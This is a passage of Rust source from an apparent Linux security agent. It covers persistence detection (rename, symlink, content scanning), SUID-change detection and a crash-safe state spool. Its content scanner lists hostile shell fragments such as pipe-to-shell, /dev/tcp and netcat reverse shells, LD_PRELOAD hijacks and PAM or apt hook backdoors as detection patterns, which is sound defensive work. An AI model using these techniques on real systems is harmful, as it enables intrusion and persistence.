        "/.zprofile",
        "/.zshenv",
    ];
    PREFIXES.iter().any(|p| path.starts_with(p)) || SUFFIXES.iter().any(|p| path.contains(p))
}

/// Detect atomic rename-into-persistence attacks (e.g. `/tmp/.stage` renamed
/// into `/etc/systemd/system/backdoor.service` or `/etc/cron.d/job`).
///
/// The live `Kind::File` rename hook carries only the destination path, so
/// callers pass `old_path = ""`; the staging-origin escalation to Critical is
/// therefore reachable only for a caller that actually knows the source (e.g.
/// a direct classification or a test). The live path reports **High**, which
/// still fires; it does not silently claim a staging origin it cannot see.
pub fn classify_rename_into_persistence(
    old_path: &str,
    new_path: &str,
) -> Option<PersistenceBlindSpotFinding> {
    let is_persist = rename_targets_persistence(new_path);
    if !is_persist {
        return None;
    }
    let canon_old = if old_path.is_empty() {
        String::new()
    } else {
        crate::detect::canonicalize_lexical_path(old_path)
    };
    let from_staging = STAGING_PREFIXES.iter().any(|p| canon_old.starts_with(p));
    let severity = if from_staging {
        Severity::Critical
    } else {
        Severity::High
    };
    Some(PersistenceBlindSpotFinding {
        kind: "persistence_rename_into_path",
        mitre: "T1543.002",
        severity,
        summary: format!(
            "atomic rename into persistence path: {old_path} -> {new_path} (staging_origin={from_staging})"
        ),
        matched_tags: if from_staging {
            vec!["rename_into_persistence", "staging_origin"]
        } else {
            vec!["rename_into_persistence"]
        },
    })
}

/// Detect symlink-based persistence enablement (e.g. `systemd` `.wants/` or
/// `.requires/` symlinks, SysV `/etc/rc*.d/S*`, or XDG autostart symlinks).
pub fn classify_symlink_enablement(
    link_path: &str,
    target_path: &str,
) -> Option<PersistenceBlindSpotFinding> {
    let is_systemd_wants = link_path.contains(".wants/") || link_path.contains(".requires/");
    let is_rc_start = link_path.starts_with("/etc/rc") && link_path.contains("/S");
    let is_autostart = link_path.contains("/autostart/") && link_path.ends_with(".desktop");
    if !(is_systemd_wants || is_rc_start || is_autostart) {
        return None;
    }
    let target_suspicious = STAGING_PREFIXES.iter().any(|p| target_path.starts_with(p))
        || target_path.starts_with("/home/");
    let severity = if target_suspicious {
        Severity::Critical
    } else {
        Severity::High
    };
    Some(PersistenceBlindSpotFinding {
        kind: "persistence_symlink_enablement",
        mitre: "T1543.002",
        severity,
        summary: format!("persistence symlink enablement: {link_path} -> {target_path}"),
        matched_tags: if target_suspicious {
            vec!["symlink_enablement", "suspicious_target"]
        } else {
            vec!["symlink_enablement"]
        },
    })
}

/// Hard byte cap for opt-in privacy-safe persistence content inspection (aligned with 64 KiB caller cap, RASA-028).
pub const MAX_CONTENT_INSPECT_BYTES: usize = 65_536;

/// Paths that may contain credentials/secrets and are ALWAYS refused by the
/// privacy-safe content inspector.
pub fn is_privacy_refused_path(path: &str) -> bool {
    // R29-T3-02: Match secret-bearing files by canonical path or sensitive
    // directory boundary rather than broad substrings so persistence artifacts
    // named e.g. `/etc/systemd/system/secrets.service` or `/etc/cron.d/shadow-sync`
    // are NOT blinded from content inspection.
    let canon = crate::detect::canonicalize_lexical_path(path).to_ascii_lowercase();
    let base = canon.rsplit('/').next().unwrap_or("");
    canon == "/etc/shadow"
        || canon == "/etc/shadow-"
        || canon == "/etc/gshadow"
        || canon == "/etc/gshadow-"
        || canon == "/etc/sudoers"
        || canon.starts_with("/etc/sudoers.d/")
        || canon == "/etc/ssh/sshd_config"
        || canon.starts_with("/etc/ssh/sshd_config.d/")
        || canon.starts_with("/etc/pam.d/")
        || canon.contains("/.ssh/")
        || canon.contains("/secrets/")
        || base == "secrets"
        || base == "authorized_keys"
        || canon.ends_with(".key")
        || canon.ends_with(".pem")
        || canon.ends_with(".p12")
}

/// Strictly bounded, privacy-safe behavioral scanner for non-secret persistence
/// artifacts (e.g. systemd units, cron files, rc.local, profile.d scripts).
///
/// Never returns raw file contents — emits ONLY behavioral pattern tags.
/// Returns true when `path` is a known Linux persistence configuration surface
/// eligible for bounded, `O_NOFOLLOW` content-level inspection.
/// WRD-14: Persistence configuration surfaces scanned strictly for static
/// behavioral tags (zero raw file contents ever returned or logged) while
/// keeping private keys, `/etc/shadow`, and generic entropy sampling refused.
fn is_tag_only_persistence_surface(path: &str) -> bool {
    let p = crate::detect::canonicalize_lexical_path(path).to_ascii_lowercase();
    p.starts_with("/etc/pam.d/") || p.ends_with("/.ssh/authorized_keys")
}

pub fn is_persistence_artifact_path(path: &str) -> bool {
    if is_privacy_refused_path(path) && !is_tag_only_persistence_surface(path) {
        return false;
    }
    // R41-T2-05: Canonicalize lexically before matching persistence artifact paths.
    let p = crate::detect::canonicalize_lexical_path(path).to_ascii_lowercase();
    p == "/etc/ld.so.preload"
        || p == "/etc/crontab"
        || p == "/etc/rc.local"
        || p.starts_with("/etc/systemd/system/")
        || p.starts_with("/etc/cron.")
        || p.starts_with("/var/spool/cron/")
        || p.starts_with("/etc/profile.d/")
        || p.starts_with("/etc/pam.d/")
        || p.starts_with("/etc/udev/rules.d/")
        || p.starts_with("/etc/modprobe.d/")
        || p.starts_with("/etc/apt/apt.conf.d/")
        || p.ends_with("/.bashrc")
        || p.ends_with("/.bash_profile")
        || p.ends_with("/.profile")
        || p.ends_with("/.zshrc")
        || p.ends_with("/.ssh/authorized_keys")
        || p.contains("/.git/hooks/")
}

pub fn inspect_persistence_content_safe(
    path: &str,
    bytes: &[u8],
) -> Option<PersistenceBlindSpotFinding> {
    if (is_privacy_refused_path(path) && !is_tag_only_persistence_surface(path)) || bytes.is_empty()
    {
        return None;
    }
    let slice = &bytes[..bytes.len().min(MAX_CONTENT_INSPECT_BYTES)];
    let text = String::from_utf8_lossy(slice).to_ascii_lowercase();

    let patterns: &[(&str, &str)] = &[
        ("curl ", "remote_fetch_curl"),
        ("wget ", "remote_fetch_wget"),
        ("| sh", "piped_shell_exec"),
        ("| bash", "piped_bash_exec"),
        ("/dev/tcp/", "bash_dev_tcp_reverse_shell"),
        ("base64 -d", "encoded_payload_decode"),
        ("base64 --decode", "encoded_payload_decode"),
        ("ld_preload=", "ld_preload_hijack"),
        ("execstart=/tmp/", "systemd_exec_from_tmp"),
        ("execstart=/dev/shm/", "systemd_exec_from_shm"),
        ("execstart=/var/tmp/", "systemd_exec_from_vartmp"),
        ("execstartpre=", "systemd_exec_pre_hook"),
        ("execstartpost=", "systemd_exec_post_hook"),
        ("nc -e", "netcat_reverse_shell"),
        ("ncat -e", "netcat_reverse_shell"),
        ("socat ", "socat_reverse_shell"),
        ("python3 -c", "inline_python_exec"),
        ("python -c", "inline_python_exec"),
        ("perl -e", "inline_perl_exec"),
        ("pam_exec.so", "pam_exec_backdoor"),
        ("run+=", "udev_rule_exec"),
        ("dpkg::pre-invoke", "apt_hook_persistence"),
        ("apt::update::pre-invoke", "apt_hook_persistence"),
        ("command=\"", "ssh_authorized_keys_forced_cmd"),
    ];

    let mut tags: Vec<&'static str> = Vec::new();
    // R41-T2-05: Canonicalize path before matching `/etc/ld.so.preload` and `/etc/modprobe.d/`.
    let path_l = crate::detect::canonicalize_lexical_path(path).to_ascii_lowercase();
    // Any non-comment shared library entry in /etc/ld.so.preload is Critical (T1574.006).
    if path_l == "/etc/ld.so.preload"
        && text.lines().any(|l| {
            let t = l.trim();
            !t.is_empty() && !t.starts_with('#') && t.contains(".so")
        })
    {
        tags.push("etc_ld_so_preload_entry");
    }
    // modprobe.d `install <mod> <cmd>` arbitrary command execution persistence.
    if path_l.starts_with("/etc/modprobe.d/")
        && text.lines().any(|l| l.trim_start().starts_with("install "))
    {
        tags.push("modprobe_install_exec");
    }
    // R29-T3-07: Detect systemd ExecStart* directives even with whitespace around '='
    // or valid systemd command prefix modifiers (-, @, +, !, !!, :).
    for line in text.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with('#') || trimmed.starts_with(';') {
            continue;
        }
        if let Some((lhs, rhs)) = trimmed.split_once('=') {
            let key = lhs.trim();
            if key == "execstart" || key == "execstartpre" || key == "execstartpost" {
                let cmd = rhs
                    .trim_start()
                    .trim_start_matches(|c: char| matches!(c, '-' | '@' | '+' | '!' | ':'))
                    .trim_start();
                let staging_tag = if cmd.starts_with("/tmp/") {
                    Some("systemd_exec_from_tmp")
                } else if cmd.starts_with("/dev/shm/") {
                    Some("systemd_exec_from_shm")
                } else if cmd.starts_with("/var/tmp/") {
                    Some("systemd_exec_from_vartmp")
                } else {
                    None
                };
                if let Some(tag) = staging_tag {
                    if !tags.contains(&tag) {
                        tags.push(tag);
                    }
                }
            }
        }
    }
    for &(needle, tag) in patterns {
        if text.contains(needle) && !tags.contains(&tag) {
            tags.push(tag);
        }
    }
    // R41-T2-05: Detect pipe-to-shell variants (`|sh`, `|  /bin/bash`, `| dash`, `| zsh`).
    for part in text.split('|').skip(1) {
        let first = part
            .trim_start()
            .split_whitespace()
            .next()
            .unwrap_or("")
            .trim_matches(|c| matches!(c, '\'' | '"' | ';' | ')' | '`'));
        let base = first.rsplit('/').next().unwrap_or(first);
        if matches!(base, "sh" | "dash" | "zsh") && !tags.contains(&"piped_shell_exec") {
            tags.push("piped_shell_exec");
        } else if base == "bash" && !tags.contains(&"piped_bash_exec") {
            tags.push("piped_bash_exec");
            if !tags.contains(&"piped_shell_exec") {
                tags.push("piped_shell_exec");
            }
        }
    }
    if tags.is_empty() {
        return None;
    }

    let critical = tags.iter().any(|&t| {
        matches!(
            t,
            "bash_dev_tcp_reverse_shell"
                | "ld_preload_hijack"
                | "etc_ld_so_preload_entry"
                | "pam_exec_backdoor"
                | "apt_hook_persistence"
                | "modprobe_install_exec"
                | "ssh_authorized_keys_forced_cmd"
                | "systemd_exec_from_tmp"
                | "systemd_exec_from_shm"
                | "netcat_reverse_shell"
        )
    }) || (tags.contains(&"remote_fetch_curl")
        && tags.contains(&"piped_shell_exec"));

    Some(PersistenceBlindSpotFinding {
        kind: "persistence_content_suspicious",
        mitre: "T1059.004",
        severity: if critical {
            Severity::Critical
        } else {
            Severity::High
        },
        summary: format!(
            "suspicious behavioral pattern(s) in persistence artifact {path} (tags={:?}, inspected={}B)",
            tags,
            slice.len()
        ),
        matched_tags: tags,
    })
}

// ============================================================================
// 4. PRIVILEGE & PERMISSION GAP CLOSERS (SUID/SGID CHMOD & NO_NEW_PRIVS)
// ============================================================================

const MODE_ISUID: u32 = 0o4000;
const MODE_ISGID: u32 = 0o2000;
const MODE_IWOTH: u32 = 0o0002;

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct PrivilegeModeFinding {
    pub mitre: &'static str,
    pub severity: Severity,
    pub summary: String,
    pub setuid: bool,
    pub setgid: bool,
}

/// Detect `chmod` setting SUID/SGID bits (`T1548.001`), elevating to Critical
/// when applied inside writable staging paths or on world-writable files.
pub fn analyze_mode_change(path: &str, new_mode: u32) -> Option<PrivilegeModeFinding> {
    let setuid = (new_mode & MODE_ISUID) != 0;
    let setgid = (new_mode & MODE_ISGID) != 0;
    if !setuid && !setgid {
        return None;
    }
    // R41-T2-05: Canonicalize path before checking staging / home prefixes.
    let canon_path = crate::detect::canonicalize_lexical_path(path);
    let in_staging = STAGING_PREFIXES.iter().any(|p| canon_path.starts_with(p))
        || canon_path.starts_with("/home/");
    let world_writable = (new_mode & MODE_IWOTH) != 0;
    let severity = if in_staging || world_writable {
        Severity::Critical
    } else {
        Severity::High
    };
    Some(PrivilegeModeFinding {
        mitre: "T1548.001",
        severity,
        summary: format!(
            "privileged mode bits set on {path} (mode={new_mode:#o}, suid={setuid}, sgid={setgid}, staging={in_staging})"
        ),
        setuid,
        setgid,
    })
}

/// Parse `NoNewPrivs:` from `/proc/<pid>/status` content without relying on BTF
/// bitfield availability. Returns `Some(true/false)` when present, `None` when
/// absent or unreadable.
pub fn parse_proc_status_no_new_privs(status_text: &str) -> Option<bool> {
    for line in status_text.lines() {
        if let Some(rest) = line.strip_prefix("NoNewPrivs:") {
            match rest.trim() {
                "1" => return Some(true),
                "0" => return Some(false),
                _ => return None,
            }
        }
    }
    None
}

/// Live helper reading `/proc/<pid>/status` for `NoNewPrivs:`.
pub fn read_proc_no_new_privs(pid: u32) -> Option<bool> {
    let text = std::fs::read_to_string(format!("/proc/{pid}/status")).ok()?;
    parse_proc_status_no_new_privs(&text)
}

// ============================================================================
// 5. DISK-BACKED DURABLE SPOOL FOR ACKs & NETWORK TELEMETRY DIGESTS
// ============================================================================

/// Maximum byte size accepted when loading persisted local state files
/// (spools, replay ledger, anti-rollback state) to prevent local DoS/OOM (WZ-08, P0 #5).
pub const DEFAULT_STATE_FILE_MAX_BYTES: usize = 4 * 1024 * 1024;

/// Structured state-file load classification separating first-run absence from
/// corruption, oversize, symlink attacks, and permission/I/O failures (P0 #5).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum StateLoadError {
    /// File does not exist (`ENOENT`); permitted ONLY for first-run bootstrap.
    NotFoundFirstRun,
    /// File exceeded `limit` bytes (detected by reading `limit + 1` bytes).
    Oversized { limit: usize },
    /// Permission denied opening the state file (`EACCES` / `EPERM`).
    PermissionDenied,
    /// Target is a symlink (`ELOOP`) or non-regular file (FIFO, socket, device, dir).
    SymlinkOrNonRegular,
    /// File bytes are not valid UTF-8.
    InvalidUtf8,
    /// Existing file is zero-byte or contains malformed JSON/lines.
    CorruptedFormat(String),
    /// Other OS I/O error.
    IoError(String),
}

impl std::fmt::Display for StateLoadError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            StateLoadError::NotFoundFirstRun => write!(f, "state file not found (first run)"),
            StateLoadError::Oversized { limit } => {
                write!(f, "state file exceeds maximum allowed size ({limit} bytes)")
            }
            StateLoadError::PermissionDenied => write!(f, "permission denied reading state file"),
            StateLoadError::SymlinkOrNonRegular => {
                write!(f, "state path is a symlink or non-regular file")
            }
            StateLoadError::InvalidUtf8 => write!(f, "state file contains invalid UTF-8"),
            StateLoadError::CorruptedFormat(msg) => write!(f, "corrupted state file: {msg}"),
            StateLoadError::IoError(msg) => write!(f, "state file I/O error: {msg}"),
        }
    }
}

impl std::error::Error for StateLoadError {}

/// Structured atomic-write error separating pre-rename failures (old file intact)
/// from post-rename parent-directory `fsync` failures (renamed, durability unconfirmed) (P0 #4).
#[derive(Debug)]
pub enum AtomicWriteError {
    InvalidParentDir(String),
    UnsafeParentPermissions { path: PathBuf, mode: u32 },
    PreRename(std::io::Error),
    PostRenameDirSyncUnconfirmed(std::io::Error),
}

impl std::fmt::Display for AtomicWriteError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            AtomicWriteError::InvalidParentDir(m) => write!(f, "invalid parent directory: {m}"),
            AtomicWriteError::UnsafeParentPermissions { path, mode } => {
                // Report the actual hazard: group-write and world-write are distinct
                // refusals, and conflating them produced a misleading "world-writable"
                // message for a merely group-writable parent.
                let hazard = if mode & 0o002 != 0 {
                    "world-writable"
                } else if mode & 0o020 != 0 {
                    "group-writable"
                } else {
                    "insecure-permission"
                };
                write!(
                    f,
                    "insecure {hazard} parent directory {} (mode={mode:#o})",
                    path.display()
                )
            }
            AtomicWriteError::PreRename(e) => write!(f, "pre-rename atomic write failed: {e}"),
            AtomicWriteError::PostRenameDirSyncUnconfirmed(e) => write!(
                f,
                "rename succeeded but parent directory fsync failed (durability unconfirmed): {e}"
            ),
        }
    }
}

impl std::error::Error for AtomicWriteError {}

/// Structured transactional spool error (P0 #3).
#[derive(Debug)]
pub enum SpoolError {
    Serialization(String),
    Persistence(AtomicWriteError),
    MemoryOnlyDisallowed,
}

impl std::fmt::Display for SpoolError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            SpoolError::Serialization(m) => write!(f, "spool serialization failed: {m}"),
            SpoolError::Persistence(e) => write!(f, "spool persistence failed: {e}"),
            SpoolError::MemoryOnlyDisallowed => {
                write!(
                    f,
                    "memory-only spool is disallowed for security-critical state"
                )
            }
        }
    }
}

impl std::error::Error for SpoolError {}

/// Strict state-file reader (`O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC`):
/// distinguishes `NotFoundFirstRun`, `Oversized` (by reading `max_bytes + 1`),
/// `PermissionDenied`, `SymlinkOrNonRegular`, and `IoError` (P0 #5).
pub fn read_state_file_strict(path: &Path, max_bytes: usize) -> Result<Vec<u8>, StateLoadError> {
    use std::io::Read;
    use std::os::unix::fs::OpenOptionsExt;

    let file = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC)
        .open(path)
        .map_err(|e| match e.raw_os_error() {
            Some(libc::ENOENT) => StateLoadError::NotFoundFirstRun,
            Some(libc::ELOOP) => StateLoadError::SymlinkOrNonRegular,
            Some(libc::EACCES) | Some(libc::EPERM) => StateLoadError::PermissionDenied,
            _ => StateLoadError::IoError(e.to_string()),
        })?;
    let meta = file
        .metadata()
        .map_err(|e| StateLoadError::IoError(e.to_string()))?;
    if !meta.file_type().is_file() {
        return Err(StateLoadError::SymlinkOrNonRegular);
    }
    let limit_plus_one = (max_bytes as u64).saturating_add(1);
    let mut buf = Vec::with_capacity(max_bytes.min(4096));
    file.take(limit_plus_one)
        .read_to_end(&mut buf)
        .map_err(|e| StateLoadError::IoError(e.to_string()))?;
    if buf.len() > max_bytes {
        return Err(StateLoadError::Oversized { limit: max_bytes });
    }
    Ok(buf)
}

/// Quarantine a corrupted existing state file by renaming it to
/// `<filename>.corrupt.<unix_secs>` so forensic evidence is preserved and
/// subsequent runs do not silently re-parse garbage (P0 #5).
pub fn quarantine_corrupted_state(path: &Path) -> Option<PathBuf> {
    use std::ffi::CString;
    use std::os::unix::ffi::OsStrExt;
    use std::os::unix::io::AsRawFd;
    use std::sync::atomic::{AtomicU64, Ordering};
    static SEQ: AtomicU64 = AtomicU64::new(0);
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let fname = path.file_name()?.to_str()?;
    let parent = match path.parent() {
        Some(p) if !p.as_os_str().is_empty() => p,
        _ => Path::new("."),
    };
    let parent_fd = crate::secure_fs::open_secure_directory(
        parent,
        crate::secure_fs::TrustPolicy::spool(),
    )
    .ok()?;
    let seq = SEQ.fetch_add(1, Ordering::Relaxed);
    let dest_name = format!("{fname}.corrupt.{ts}.{seq}");
    let dest = parent.join(&dest_name);
    let old_c = CString::new(fname.as_bytes()).ok()?;
    let new_c = CString::new(dest_name.as_bytes()).ok()?;
    let dir_fd = parent_fd.as_raw_fd();
    // R17-T2-03: Try atomic kernel `renameat2(..., RENAME_NOREPLACE)` first; fall
    // back to `fstatat` + `renameat` only when the kernel/FS returns ENOSYS/EINVAL.
    #[cfg(target_os = "linux")]
    let mut renamed = false;
    #[cfg(not(target_os = "linux"))]
    let renamed = false;
    #[cfg(target_os = "linux")]
    {
        let rc2 = unsafe {
            libc::syscall(
                libc::SYS_renameat2,
                dir_fd,
                old_c.as_ptr(),
                dir_fd,
                new_c.as_ptr(),
                libc::RENAME_NOREPLACE,
            )
        };
        if rc2 == 0 {
            renamed = true;
        } else {
            let err = std::io::Error::last_os_error().raw_os_error();
            if err != Some(libc::ENOSYS) && err != Some(libc::EINVAL) {
                return None;
            }
        }
    }
    if !renamed {
        // R36-T1-04: Atomic no-clobber publication via linkat + unlinkat
        // instead of racy fstatat + renameat fallback.
        let rc = unsafe { libc::linkat(dir_fd, old_c.as_ptr(), dir_fd, new_c.as_ptr(), 0) };
        if rc != 0 {
            return None;
        }
        let _ = unsafe { libc::unlinkat(dir_fd, old_c.as_ptr(), 0) };
    }
    if unsafe { libc::fsync(dir_fd) } != 0 {
        return None;
    }
    Some(dest)
}

/// Hardened atomic file writer with strict parent-directory FD validation and
/// mandatory parent-directory `fsync` error propagation (P0 #4).
///
/// Steps:
/// 1. Opens parent directory with `O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC`.
/// 2. Verifies parent directory is not world-writable (`0o002`); the sticky bit
///    does not exempt a parent directory, and group write alone is accepted
///    when the directory is owned by this process.
/// 3. Creates unique sibling temp file (`O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC`, mode `0600`).
/// 4. Writes all bytes and calls `file.sync_all()` (`fsync`).
/// 5. Atomically renames temp file into `target`.
/// 6. Calls `dir_fd.sync_all()` (`fsync`) on the held parent directory FD, returning
///    `Err(AtomicWriteError::PostRenameDirSyncUnconfirmed)` if directory sync fails.
pub fn atomic_write_0600_nofollow_strict(
    target: &Path,
    data: &[u8],
) -> Result<(), AtomicWriteError> {
    if target
        .parent()
        .map(|d| d.as_os_str().is_empty())
        .unwrap_or(true)
    {
        return Err(AtomicWriteError::InvalidParentDir(format!(
            "target {} has no explicit parent directory",
            target.display()
        )));
    }
    // Delegate to `secure_fs::atomic_write` which performs true dirfd-anchored
    // `openat`, `fchmod`, `sync_all`, `renameat`, `unlinkat`, and parent `dir_fd.sync_all()`.
    match crate::secure_fs::atomic_write(
        target,
        data,
        0o600,
        crate::secure_fs::TrustPolicy::spool(),
    ) {
        Ok(crate::secure_fs::WriteOutcome::PublishedDurable) => Ok(()),
        Ok(crate::secure_fs::WriteOutcome::PublishedUnconfirmed) => {
            Err(AtomicWriteError::PostRenameDirSyncUnconfirmed(
                std::io::Error::other("renameat succeeded but parent dir_fd fsync failed"),
            ))
        }
        Ok(crate::secure_fs::WriteOutcome::NotPublished) => Err(AtomicWriteError::PreRename(
            std::io::Error::other("atomic_write did not publish"),
        )),
        Err(e) => {
            let msg = format!("{e:#}");
            if msg.contains("world writable")
                || msg.contains("group writable")
                || msg.contains("group/world-writable")
                || msg.contains("group-writable")
                || msg.contains("world-writable")
            {
                let parent = target.parent().unwrap_or(target).to_path_buf();
                #[cfg(unix)]
                let actual_mode = {
                    use std::os::unix::fs::MetadataExt;
                    std::fs::symlink_metadata(&parent)
                        .map(|m| m.mode() & 0o7777)
                        .unwrap_or(0o777)
                };
                #[cfg(not(unix))]
                let actual_mode = 0o777;
                Err(AtomicWriteError::UnsafeParentPermissions {
                    path: parent,
                    mode: actual_mode,
                })
            } else {
                Err(AtomicWriteError::PreRename(std::io::Error::other(msg)))
            }
        }
    }
}

/// Compatibility wrapper returning `std::io::Result<()>` while preserving strict
/// parent-directory validation and `fsync` error propagation (P0 #4).
pub fn atomic_write_0600_nofollow(target: &Path, data: &[u8]) -> std::io::Result<()> {
    atomic_write_0600_nofollow_strict(target, data)
        .map_err(|e| std::io::Error::other(e.to_string()))
}

/// Transactional, Copy-on-Write JSONL spool (P0 #3, P0 #5).
///
/// Invariant: `self.items` in memory NEVER diverges from the durable file on disk.
/// Every `try_*` mutation builds a candidate queue, serializes ALL items first
/// (failing loudly on any serialization error), atomically writes + renames +
/// parent-dir fsyncs, and ONLY updates `self.items` after durable commit succeeds.
#[derive(Debug)]
pub struct DurableSpool<T> {
    path: Option<PathBuf>,
    cap: usize,
    items: VecDeque<T>,
    pub dropped_total: u64,
    pub flush_error_total: u64,
}

impl<T: Serialize + DeserializeOwned + Clone> DurableSpool<T> {
    /// Strict fail-closed loader for security-critical state (P0 #3, P0 #5).
    /// Returns an empty spool ONLY on `StateLoadError::NotFoundFirstRun`.
    /// Any corrupted line, invalid UTF-8, oversize, symlink, or permission error
    /// returns `Err(StateLoadError)` instead of silently resetting to empty.
    pub fn open_strict(path: PathBuf, cap: usize) -> Result<Self, StateLoadError> {
        let cap = cap.max(1);
        let mut items = VecDeque::with_capacity(cap);
        match read_state_file_strict(&path, DEFAULT_STATE_FILE_MAX_BYTES) {
            Ok(bytes) => {
                let raw = std::str::from_utf8(&bytes).map_err(|_| StateLoadError::InvalidUtf8)?;
                for (lineno, line) in raw.lines().enumerate() {
                    let trimmed = line.trim();
                    if trimmed.is_empty() {
                        continue;
                    }
                    let item = serde_json::from_str::<T>(trimmed).map_err(|e| {
                        StateLoadError::CorruptedFormat(format!("line {}: {e}", lineno + 1))
                    })?;
                    if items.len() >= cap {
                        let _ = items.pop_front();
                    }
                    items.push_back(item);
                }
            }
            Err(StateLoadError::NotFoundFirstRun) => {}
            Err(e) => return Err(e),
        }
        Ok(Self {
            path: Some(path),
            cap,
            items,
            dropped_total: 0,
            flush_error_total: 0,
        })
    }

    /// Best-effort loader retained for non-critical callers/legacy tests.
    pub fn open(path: Option<PathBuf>, cap: usize) -> Self {
        let cap = cap.max(1);
        if let Some(p) = path {
            match Self::open_strict(p.clone(), cap) {
                Ok(sp) => sp,
                Err(e) => {
                    // R29-T3-03: Never silently overwrite an unreadable/corrupted
                    // spool file on next flush. Detach the path (fail closed in
                    // memory) and record the error so forensic evidence on disk is
                    // preserved for operator inspection.
                    log::error!(
                        "durable_spool: open({}) failed ({e}); detaching path to avoid overwriting on-disk records",
                        p.display()
                    );
                    Self {
                        path: None,
                        cap,
                        items: VecDeque::with_capacity(cap),
                        dropped_total: 0,
                        flush_error_total: 1,
                    }
                }
            }
        } else {
            Self {
                path: None,
                cap,
                items: VecDeque::with_capacity(cap),
                dropped_total: 0,
                flush_error_total: 0,
            }
        }
    }

    fn serialize_candidate(candidate: &VecDeque<T>) -> Result<Vec<u8>, SpoolError> {
        let mut buf = String::new();
        for item in candidate {
            let line = serde_json::to_string(item)
                .map_err(|e| SpoolError::Serialization(e.to_string()))?;
            buf.push_str(&line);
            buf.push('\n');
        }
        Ok(buf.into_bytes())
    }

    fn persist_candidate(
        &mut self,
        candidate: VecDeque<T>,
        dropped_inc: u64,
    ) -> Result<(), SpoolError> {
        let bytes = Self::serialize_candidate(&candidate)?;
        if let Some(ref p) = self.path {
            if let Some(parent) = p.parent() {
                if !parent.as_os_str().is_empty() {
                    if let Err(e) = std::fs::create_dir_all(parent) {
                        self.flush_error_total = self.flush_error_total.saturating_add(1);
                        return Err(SpoolError::Persistence(AtomicWriteError::PreRename(e)));
                    }
                }
            }
            if let Err(e) = atomic_write_0600_nofollow_strict(p, &bytes) {
                self.flush_error_total = self.flush_error_total.saturating_add(1);
                return Err(SpoolError::Persistence(e));
            }
        }
        self.items = candidate;
        self.dropped_total = self.dropped_total.saturating_add(dropped_inc);
        Ok(())
    }

    /// Transactional `push_back`: serializes and durably persists BEFORE mutating memory (P0 #3).
    pub fn try_push_back(&mut self, item: T) -> Result<Option<T>, SpoolError> {
        let mut cand = self.items.clone();
        let mut evicted = None;
        let mut drop_inc = 0u64;
        if cand.len() >= self.cap {
            evicted = cand.pop_front();
            drop_inc = 1;
        }
        cand.push_back(item);
        self.persist_candidate(cand, drop_inc)?;
        Ok(evicted)
    }

    /// Transactional `push_front`: serializes and durably persists BEFORE mutating memory (P0 #3).
    pub fn try_push_front(&mut self, item: T) -> Result<Option<T>, SpoolError> {
        let mut cand = self.items.clone();
        let mut evicted = None;
        let mut drop_inc = 0u64;
        if cand.len() >= self.cap {
            evicted = cand.pop_back();
            drop_inc = 1;
        }
        cand.push_front(item);
        self.persist_candidate(cand, drop_inc)?;
        Ok(evicted)
    }

    /// Transactional `commit_front`: removes front item ONLY if disk commit succeeds (P0 #3).
    pub fn try_commit_front(&mut self) -> Result<Option<T>, SpoolError> {
        if self.items.is_empty() {
            return Ok(None);
        }
        let mut cand = self.items.clone();
        let removed = cand.pop_front();
        self.persist_candidate(cand, 0)?;
        Ok(removed)
    }

    /// Transactional `rotate_front_to_back`: atomically updates retry item at back
    /// in one copy-on-write flush; leaves memory & disk intact on error (P0 #3).
    pub fn try_rotate_front_to_back(&mut self, updated: T) -> Result<(), SpoolError> {
        let mut cand = self.items.clone();
        let _ = cand.pop_front();
        cand.push_back(updated);
        self.persist_candidate(cand, 0)
    }

    pub fn push_back(&mut self, item: T) {
        if let Err(e) = self.try_push_back(item) {
            log::warn!("durable_spool: push_back failed (memory unchanged): {e}");
        }
    }

    pub fn push_front(&mut self, item: T) {
        if let Err(e) = self.try_push_front(item) {
            log::warn!("durable_spool: push_front failed (memory unchanged): {e}");
        }
    }

    /// Inspect the oldest item without removing it from memory or disk (WZ-02).
    pub fn peek_front(&self) -> Option<&T> {
        self.items.front()
    }

    /// Commit delivery of the oldest item; leaves memory untouched if disk flush fails (P0 #3).
    pub fn commit_front(&mut self) -> Option<T> {
        match self.try_commit_front() {
            Ok(item) => item,
            Err(e) => {
                log::warn!("durable_spool: commit_front failed (memory unchanged): {e}");
                None
            }
        }
    }

    pub fn rotate_front_to_back(&mut self, updated: T) -> std::io::Result<()> {
        self.try_rotate_front_to_back(updated)
            .map_err(|e| std::io::Error::other(e.to_string()))
    }

    pub fn pop_front(&mut self) -> Option<T> {
        self.commit_front()
    }

    pub fn len(&self) -> usize {
        self.items.len()
    }

    pub fn is_empty(&self) -> bool {
        self.items.is_empty()
    }

    pub fn dropped_total(&self) -> u64 {
        self.dropped_total
    }

    pub fn flush_error_total(&self) -> u64 {
        self.flush_error_total
    }

    pub fn flush(&mut self) -> std::io::Result<()> {
        let cand = self.items.clone();
        self.persist_candidate(cand, 0)
            .map_err(|e| std::io::Error::other(e.to_string()))
    }

    pub fn derive_sibling_path(base: Option<&Path>, filename: &str) -> Option<PathBuf> {
        base.and_then(|p| p.parent())
            .filter(|dir| !dir.as_os_str().is_empty())
            .map(|dir| dir.join(filename))
    }
}

/// Hardened bounded regular-file reader accepting a `&Path`:
/// delegates to [`read_state_file_strict`], returning `None` on any error or oversize.
pub fn read_bounded_regular_nofollow_path(path: &Path, max_bytes: usize) -> Option<Vec<u8>> {
    read_state_file_strict(path, max_bytes).ok()
}

/// Hardened bounded regular-file prefix reader for opt-in content/entropy
/// inspection: opens with `O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC`,
/// verifies regular file, and returns up to `max_bytes` prefix bytes.
/// (For state files that MUST fail-closed on oversize, use [`read_state_file_strict`].)
